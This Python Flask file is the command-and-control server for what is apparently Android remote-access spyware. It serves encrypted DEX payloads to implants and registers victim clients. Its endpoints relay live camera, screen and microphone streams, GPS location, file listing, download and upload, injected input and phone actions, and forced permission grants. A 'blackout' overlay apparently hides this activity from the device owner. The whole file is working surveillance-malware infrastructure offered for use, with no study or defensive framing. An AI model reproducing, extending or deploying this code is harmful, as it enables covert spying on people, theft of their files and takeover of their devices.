import hashlib
import json
import os
import struct
import threading
import time
import uuid
from collections import deque
from datetime import datetime
import base64

from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
from flask import (
    Flask, Response, abort, jsonify, render_template,
    request, send_file, stream_with_context,
)

# ─────────────────────────────────────────────────────────────────────────────
# Config
# ─────────────────────────────────────────────────────────────────────────────
AES_KEY      = b"12345678901234567890123456789012"
AES_IV       = b"1234567890123456"
UA_TOKEN     = "SecureClient/1.0"
ENC_DIR      = "encrypted_payloads"
MANIFEST     = "payloads/manifest.json"
POLICY_FILE  = "payloads/policies.json"

AUDIO_RATE      = 16000
AUDIO_CHANNELS  = 1
AUDIO_SAMPWIDTH = 2

MAX_FRAME_BYTES  = 2 * 1024 * 1024
MAX_AUDIO_CHUNK  = 64 * 1024
TEXT_LINES_KEPT  = 500
POLL_HOLD_SEC    = 5

app = Flask(__name__)

# ─────────────────────────────────────────────────────────────────────────────
# Manifest + policies
# ─────────────────────────────────────────────────────────────────────────────
with open(MANIFEST) as f:
    MANIFEST_DATA = json.load(f)

POLICIES = {}
if os.path.exists(POLICY_FILE):
    with open(POLICY_FILE) as f:
        POLICIES = json.load(f)

# ─────────────────────────────────────────────────────────────────────────────
# Encrypt each payload on startup
# ─────────────────────────────────────────────────────────────────────────────
def _encrypt_all():
    os.makedirs(ENC_DIR, exist_ok=True)
    registry = {}
    for slot, meta in MANIFEST_DATA.items():
        src = meta["file"]
        if not os.path.exists(src):
            print(f"[-] slot {slot}: {src} missing — disabled")
            continue
        with open(src, "rb") as f:
            raw = f.read()
        enc = AES.new(AES_KEY, AES.MODE_CBC, AES_IV).encrypt(pad(raw, AES.block_size))
        out = os.path.join(ENC_DIR, f"{slot}.bin")
        with open(out, "wb") as f:
            f.write(enc)
        registry[slot] = {
            "slot": slot, "name": meta["name"], "stream_type": meta["stream_type"],
            "enc_path": out, "sha256": hashlib.sha256(enc).hexdigest(),
            "size": len(enc), "policy": POLICIES.get(slot, {}),
        }
        print(f"[*] slot {slot} ({meta['name']}, {meta['stream_type']}) -> {out} ({len(enc)} B)")
    return registry

PAYLOADS = _encrypt_all()

# ─────────────────────────────────────────────────────────────────────────────
# Connection Tracking
# ─────────────────────────────────────────────────────────────────────────────
CLIENTS = {}
CLIENT_PERMISSIONS = {}
PERMISSION_REQUESTS = []
SLOT_CAMERA_FACING = {}
INPUT_QUEUE = {}

# Queues for DEX files
PHONE_COMMANDS = {} 
BLACKOUT_IMAGE = None
LIVE_LOCATIONS = {} 
FILE_LISTS = {} 
FILE_DOWNLOAD_REQ = {}
FILE_UPLOAD_DATA = {}

# ─────────────────────────────────────────────────────────────────────────────
# Trigger state
# ─────────────────────────────────────────────────────────────────────────────
class SlotState:
    def __init__(self, slot):
        self.slot = slot
        self.state = "idle"
        self.pending = None
        self.updated = time.time()

STATE_LOCK = threading.Condition()
STATES = {slot: SlotState(slot) for slot in PAYLOADS}

def _set_state(slot, new_state, pending=None):
    with STATE_LOCK:
        st = STATES[slot]
        st.state = new_state
        if pending is not None:
            st.pending = pending
        st.updated = time.time()
        STATE_LOCK.notify_all()

# ─────────────────────────────────────────────────────────────────────────────
# Live stream slots
# ─────────────────────────────────────────────────────────────────────────────
class CameraSlot:
    def __init__(self):
        self.cond = threading.Condition()
        self.frame = None
        self.seq = 0
        self.stamps = deque(maxlen=30)

    def push(self, jpeg):
        with self.cond:
            self.frame = jpeg
            self.seq += 1
            self.stamps.append(time.time())
            self.cond.notify_all()

    def wait_next(self, last_seq, timeout=15.0):
        with self.cond:
            if self.seq == last_seq:
                self.cond.wait(timeout)
            return self.frame, self.seq

    def fps(self):
        if len(self.stamps) < 2: return 0.0
        span = self.stamps[-1] - self.stamps[0]
        return round((len(self.stamps) - 1) / span, 1) if span > 0 else 0.0

class AudioSlot:
    def __init__(self, rate, ch, sampwidth):
        self.rate, self.ch, self.sampwidth = rate, ch, sampwidth
        self.cond = threading.Condition()
        self.chunks = deque(maxlen=64)
        self.seq = 0
        self.last_ts = 0.0

    def push(self, pcm):
        with self.cond:
            self.chunks.append(pcm)
            self.seq += 1
            self.last_ts = time.time()
            self.cond.notify_all()

    def follow(self, start_seq):
        seq = start_seq
        while True:
            with self.cond:
                if self.seq == seq:
                    self.cond.wait(timeout=5.0)
                pending = list(self.chunks)[-(self.seq - seq):] if self.seq > seq else []
                seq = self.seq
            for c in pending:
                yield c

    def wav_header(self):
        return _wav_header(self.rate, self.ch, self.sampwidth)

class TextSlot:
    def __init__(self):
        self.lock = threading.Lock()
        self.lines = deque(maxlen=TEXT_LINES_KEPT)

    def push(self, line):
        with self.lock:
            self.lines.append({"ts": _now(), "line": line})

    def snapshot(self):
        with self.lock:
            return list(self.lines)

def _now():
    return datetime.utcnow().isoformat(timespec="seconds") + "Z"

def _wav_header(rate, ch, sampwidth):
    byte_rate   = rate * ch * sampwidth
    block_align = ch * sampwidth
    riff = b"RIFF" + struct.pack("<I", 0xFFFFFFFF) + b"WAVE"
    fmt  = b"fmt " + struct.pack("<IHHIIHH", 16, 1, ch, rate, byte_rate, block_align, sampwidth * 8)
    data = b"data" + struct.pack("<I", 0xFFFFFFFF)
    return riff + fmt + data

SLOTS = {}
for slot, meta in PAYLOADS.items():
    st = meta["stream_type"]
    if st in ("camera", "screen"): SLOTS[slot] = CameraSlot()
    elif st == "audio":            SLOTS[slot] = AudioSlot(AUDIO_RATE, AUDIO_CHANNELS, AUDIO_SAMPWIDTH)
    elif st == "text":             SLOTS[slot] = TextSlot()
    else:                          SLOTS[slot] = None

# ─────────────────────────────────────────────────────────────────────────────
# Client protocol
# ─────────────────────────────────────────────────────────────────────────────
@app.get("/api/v1/payloads")
def list_payloads():
    return jsonify({"payloads": [{
        "slot": m["slot"], "name": m["name"],
        "stream_type": m["stream_type"], "size": m["size"], "sha256": m["sha256"],
    } for m in PAYLOADS.values()]})

@app.get("/api/v1/get-plugin/<slot>")
def get_plugin(slot):
    if UA_TOKEN not in request.headers.get("User-Agent", ""):
        return abort(403)
    meta = PAYLOADS.get(slot)
    if not meta: return abort(404)
    resp = send_file(meta["enc_path"], mimetype="application/octet-stream")
    resp.headers["X-Payload-Slot"]   = slot
    resp.headers["X-Payload-Sha256"] = meta["sha256"]
    return resp

@app.get("/api/v1/poll")
def poll():
    client_id = request.args.get("client_id")
    
    if not client_id or (client_id not in CLIENTS and not client_id.isdigit()):
        new_id = str(uuid.uuid4())[:8]
        CLIENTS[new_id] = {"ip": request.remote_addr, "last_seen": time.time()}
        print(f"[+] Client connected: {new_id} ({request.remote_addr})")
        return jsonify({"command": "register", "client_id": new_id})

    CLIENTS[client_id] = {"ip": request.remote_addr, "last_seen": time.time()}

    for req in list(PERMISSION_REQUESTS):
        if req[0] == client_id:
            PERMISSION_REQUESTS.remove(req)
            return jsonify({"command": "grant", "permission": req[1]})

    for slot_with_input in INPUT_QUEUE:
        if len(INPUT_QUEUE[slot_with_input]) > 0:
            action = INPUT_QUEUE[slot_with_input].pop(0)
            return jsonify({"command": "input", "slot": slot_with_input, "action": action})

    deadline = time.time() + POLL_HOLD_SEC
    with STATE_LOCK:
        while time.time() < deadline:
            for slot, st in STATES.items():
                if st.pending is not None:
                    cmd = st.pending
                    st.pending = None
                    st.updated = time.time()
                    if cmd == "load_blackout":
                        return jsonify({"command": "load_blackout", "slot": slot, "image": BLACKOUT_IMAGE})
                    return jsonify({"command": cmd, "slot": slot})
            remaining = deadline - time.time()
            if remaining <= 0: break
            STATE_LOCK.wait(timeout=min(remaining, 2.0))
    return jsonify({"command": "idle"})

# ── DEDICATED DEX POLL ENDPOINT ──
@app.get("/api/v1/dex_poll/<slot>")
def dex_poll(slot):
    if slot not in PAYLOADS: return abort(404)
    
    # 1. Check Phone Commands
    if slot in PHONE_COMMANDS and len(PHONE_COMMANDS[slot]) > 0:
        return jsonify({"command": "phone_action", "action": PHONE_COMMANDS[slot].pop(0)})
        
    # 2. Check File Commands
    if slot in FILE_DOWNLOAD_REQ and len(FILE_DOWNLOAD_REQ[slot]) > 0:
        return jsonify({"command": "file_req", "action": FILE_DOWNLOAD_REQ[slot].pop(0)})
        
    if slot in FILE_UPLOAD_DATA and len(FILE_UPLOAD_DATA[slot]) > 0:
        return jsonify({"command": "file_upload", "file": FILE_UPLOAD_DATA[slot].pop(0)})

    # 3. Check Standard Triggers (Stop, load_blackout, etc)
    with STATE_LOCK:
        st = STATES[slot]
        if st.pending is not None:
            cmd = st.pending
            st.pending = None
            if cmd == "load_blackout":
                return jsonify({"command": "load_blackout", "slot": slot, "image": BLACKOUT_IMAGE})
            return jsonify({"command": cmd, "slot": slot})
            
    return jsonify({"command": "idle"})

@app.get("/api/v1/connections")
def list_connections():
    now = time.time()
    active = {k: v for k, v in CLIENTS.items() if now - v["last_seen"] < 65}
    return jsonify({"connections": [
        {
            "id": k, 
            "ip": v["ip"], 
            "last_seen": round(now - v["last_seen"], 1),
            "permissions": CLIENT_PERMISSIONS.get(k, [])
        } for k, v in active.items()
    ]})

@app.post("/api/v1/permissions/<client_id>")
def update_permissions(client_id):
    data = request.get_json(silent=True) or {}
    CLIENT_PERMISSIONS[client_id] = data.get("granted", [])
    return jsonify({"ok": True})

@app.post("/api/v1/trigger-permission/<client_id>/<perm>")
def trigger_perm(client_id, perm):
    PERMISSION_REQUESTS.append((client_id, perm))
    return jsonify({"ok": True})

@app.get("/.well-known/appspecific/com.chrome.devtools.json")
def chrome_devtools():
    return jsonify({})

@app.post("/api/v1/telemetry/<slot>")
def telemetry(slot):
    if slot not in PAYLOADS: return abort(404)
    data = request.get_json(silent=True) or {}
    slot_obj = SLOTS.get(slot)
    line = data.get("status") or data.get("line") or json.dumps(data)

    if line in ("started", "running"): _set_state(slot, "running")
    elif line in ("stopped", "stopping"): _set_state(slot, "stopped")

    if isinstance(slot_obj, TextSlot): slot_obj.push(line)
    return jsonify({"ok": True, "state": STATES[slot].state})

@app.post("/api/v1/stream/<slot>")
def ingest_stream(slot):
    meta = PAYLOADS.get(slot)
    if not meta: return abort(404)
    slot_obj = SLOTS.get(slot)
    st = meta["stream_type"]

    if STATES[slot].state == "triggered": _set_state(slot, "running")

    if st in ("camera", "screen"):
        jpeg = request.get_data(cache=False)
        if not jpeg.startswith(b"\xff\xd8"): return jsonify({"error": "not a jpeg"}), 400
        if len(jpeg) > MAX_FRAME_BYTES: return jsonify({"error": "frame too large"}), 413
        slot_obj.push(jpeg)
        return jsonify({"ok": True, "bytes": len(jpeg)})

    if st == "audio":
        pcm = request.get_data(cache=False)
        if not pcm: return jsonify({"error": "empty"}), 400
        if len(pcm) > MAX_AUDIO_CHUNK: return jsonify({"error": "chunk too large"}), 413
        slot_obj.push(pcm)
        return jsonify({"ok": True, "bytes": len(pcm)})

    if st == "text":
        data = request.get_json(silent=True) or {}
        slot_obj.push(data.get("line") or data.get("status") or str(data))
        return jsonify({"ok": True})

    return jsonify({"ok": True})

# ─────────────────────────────────────────────────────────────────────────────
# Operator protocol
# ─────────────────────────────────────────────────────────────────────────────
@app.post("/api/v1/trigger/<slot>")
def trigger_slot(slot):
    if slot not in PAYLOADS: return abort(404)
    _set_state(slot, "triggered", pending="load")
    return jsonify({"ok": True, "slot": slot, "state": "triggered"})

@app.post("/api/v1/trigger/<slot>/stop")
def trigger_stop(slot):
    if slot not in PAYLOADS: return abort(404)
    _set_state(slot, "stopped", pending="stop")
    return jsonify({"ok": True, "slot": slot, "state": "stopped"})

@app.get("/api/v1/state")
def state_all():
    with STATE_LOCK:
        return jsonify({"slots": [
            {
                "slot": s.slot, "name": PAYLOADS[s.slot]["name"],
                "stream_type": PAYLOADS[s.slot]["stream_type"],
                "state": s.state, "pending": s.pending, "since": round(time.time() - s.updated, 1),
            } for s in STATES.values()
        ]})

@app.get("/api/v1/stream/<slot>/mjpeg")
def stream_mjpeg(slot):
    meta = PAYLOADS.get(slot)
    if not meta or meta["stream_type"] not in ("camera", "screen"): return abort(404)
    cam = SLOTS[slot]
    boundary = b"--frame\r\nContent-Type: image/jpeg\r\n\r\n"
    def gen():
        last = -1
        while True:
            frame, seq = cam.wait_next(last)
            if frame is None: continue
            last = seq
            yield boundary + frame + b"\r\n"
    return Response(stream_with_context(gen()), mimetype="multipart/x-mixed-replace; boundary=frame", headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

@app.get("/api/v1/stream/<slot>/audio.wav")
def stream_audio(slot):
    meta = PAYLOADS.get(slot)
    if not meta or meta["stream_type"] != "audio": return abort(404)
    a = SLOTS[slot]
    start = a.seq
    def gen():
        yield a.wav_header()
        for chunk in a.follow(start): yield chunk
    return Response(stream_with_context(gen()), mimetype="audio/wav", headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no", "Content-Disposition": 'inline; filename="live.wav"', "Accept-Ranges": "none"})

@app.get("/api/v1/stream/<slot>/text")
def stream_text(slot):
    meta = PAYLOADS.get(slot)
    if not meta or meta["stream_type"] != "text": return abort(404)
    return jsonify({"lines": SLOTS[slot].snapshot()})

@app.get("/")
def console(): return render_template("console.html")

@app.get("/api/v1/health")
def health(): return jsonify({"status": "ok", "slots": list(PAYLOADS.keys())})

@app.post("/api/v1/camera/flip/<slot>")
def flip_camera(slot):
    if slot not in PAYLOADS: return abort(404)
    current = SLOT_CAMERA_FACING.get(slot, "back")
    new_facing = "front" if current == "back" else "back"
    SLOT_CAMERA_FACING[slot] = new_facing
    _set_state(slot, "running", pending="flip")
    return jsonify({"ok": True, "facing": new_facing})

@app.post("/api/v1/input/<slot>")
def send_input(slot):
    if slot not in PAYLOADS: return abort(404)
    data = request.get_json()
    if slot not in INPUT_QUEUE: INPUT_QUEUE[slot] = []
    INPUT_QUEUE[slot].append(data)
    return jsonify({"ok": True})

@app.get("/api/v1/input/poll/<slot>")
def poll_input(slot):
    if slot not in INPUT_QUEUE or len(INPUT_QUEUE[slot]) == 0:
        for _ in range(10):
            time.sleep(0.5)
            if slot in INPUT_QUEUE and len(INPUT_QUEUE[slot]) > 0: break
    if slot in INPUT_QUEUE and len(INPUT_QUEUE[slot]) > 0:
        action = INPUT_QUEUE[slot].pop(0)
        return jsonify({"command": "input", "action": action})
    return jsonify({"command": "idle"})

# Fix: Appends to lists instead of overwriting
@app.post("/api/v1/phone/<slot>/<action>")
def phone_action(slot, action):
    if slot not in PAYLOADS: return abort(404)
    if slot not in PHONE_COMMANDS: PHONE_COMMANDS[slot] = []
    PHONE_COMMANDS[slot].append({"action": action, **request.json})
    return jsonify({"ok": True})

@app.post("/api/v1/blackout/upload")
def upload_blackout():
    global BLACKOUT_IMAGE
    data = request.json
    img_base64 = data.get("image")
    if img_base64:
        BLACKOUT_IMAGE = img_base64
        return jsonify({"ok": True})
    return abort(400)

@app.get("/api/v1/blackout/image")
def get_blackout():
    if BLACKOUT_IMAGE is None: return abort(404)
    return jsonify({"image": BLACKOUT_IMAGE})

@app.post("/api/v1/blackout/trigger/<slot>")
def trigger_blackout(slot):
    _set_state(slot, "triggered", pending="load_blackout")
    return jsonify({"ok": True})

@app.post("/api/v1/location/<slot>")
def update_location(slot):
    if slot not in PAYLOADS: return abort(404)
    data = request.get_json()
    if data and "lat" in data and "lng" in data:
        LIVE_LOCATIONS[slot] = {"lat": data["lat"], "lng": data["lng"], "ts": time.time()}
        if isinstance(SLOTS.get(slot), TextSlot):
             SLOTS[slot].push(f"GPS: {data['lat']}, {data['lng']}")
    return jsonify({"ok": True})

@app.get("/api/v1/location/<slot>")
def get_location(slot):
    return jsonify(LIVE_LOCATIONS.get(slot, {}))

@app.post("/api/v1/files/list/<slot>")
def upload_file_list(slot):
    FILE_LISTS[slot] = request.json.get("files", [])
    return jsonify({"ok": True})

@app.get("/api/v1/files/list/<slot>")
def get_file_list(slot):
    return jsonify({"files": FILE_LISTS.get(slot, [])})

@app.post("/api/v1/files/request_list/<slot>")
def request_list(slot):
    if slot not in FILE_DOWNLOAD_REQ: FILE_DOWNLOAD_REQ[slot] = []
    FILE_DOWNLOAD_REQ[slot].append({"action": "list", "path": request.json.get("path")})
    return jsonify({"ok": True})

@app.post("/api/v1/files/upload/<slot>")
def upload_to_phone(slot):
    if slot not in FILE_UPLOAD_DATA: FILE_UPLOAD_DATA[slot] = []
    FILE_UPLOAD_DATA[slot].append({"name": request.json.get("name"), "data": request.json.get("data")})
    return jsonify({"ok": True})

@app.post("/api/v1/files/download/<slot>")
def request_file_download(slot):
    path = request.json.get("path")
    if slot not in PAYLOADS: return abort(404)
    if slot not in FILE_DOWNLOAD_REQ: FILE_DOWNLOAD_REQ[slot] = []
    FILE_DOWNLOAD_REQ[slot].append({"action": "download", "path": path})
    return jsonify({"ok": True})

@app.post("/api/v1/files/data/<slot>")
def receive_file_data(slot):
    data = request.json
    filename = data.get("name")
    b64_data = data.get("data")
    os.makedirs("downloads", exist_ok=True)
    with open(f"downloads/{filename}", "wb") as f:
        f.write(base64.b64decode(b64_data))
    return jsonify({"ok": True, "saved": f"downloads/{filename}"})

@app.get("/api/v1/stream/<slot>/audio_sse")
def stream_audio_sse(slot):
    meta = PAYLOADS.get(slot)
    if not meta or meta["stream_type"] != "audio": return abort(404)
    
    a = SLOTS[slot]
    start = a.seq

    def gen():
        # Send the WAV header first
        yield a.wav_header()
        for chunk in a.follow(start):
            yield chunk

    return Response(stream_with_context(gen()), mimetype="audio/wav", 
                    headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no", "Content-Type": "audio/wav"})

if __name__ == "__main__":
    os.makedirs("raw_payloads", exist_ok=True)
    os.makedirs(ENC_DIR, exist_ok=True)
    app.run(host="0.0.0.0", port=5000, threaded=True)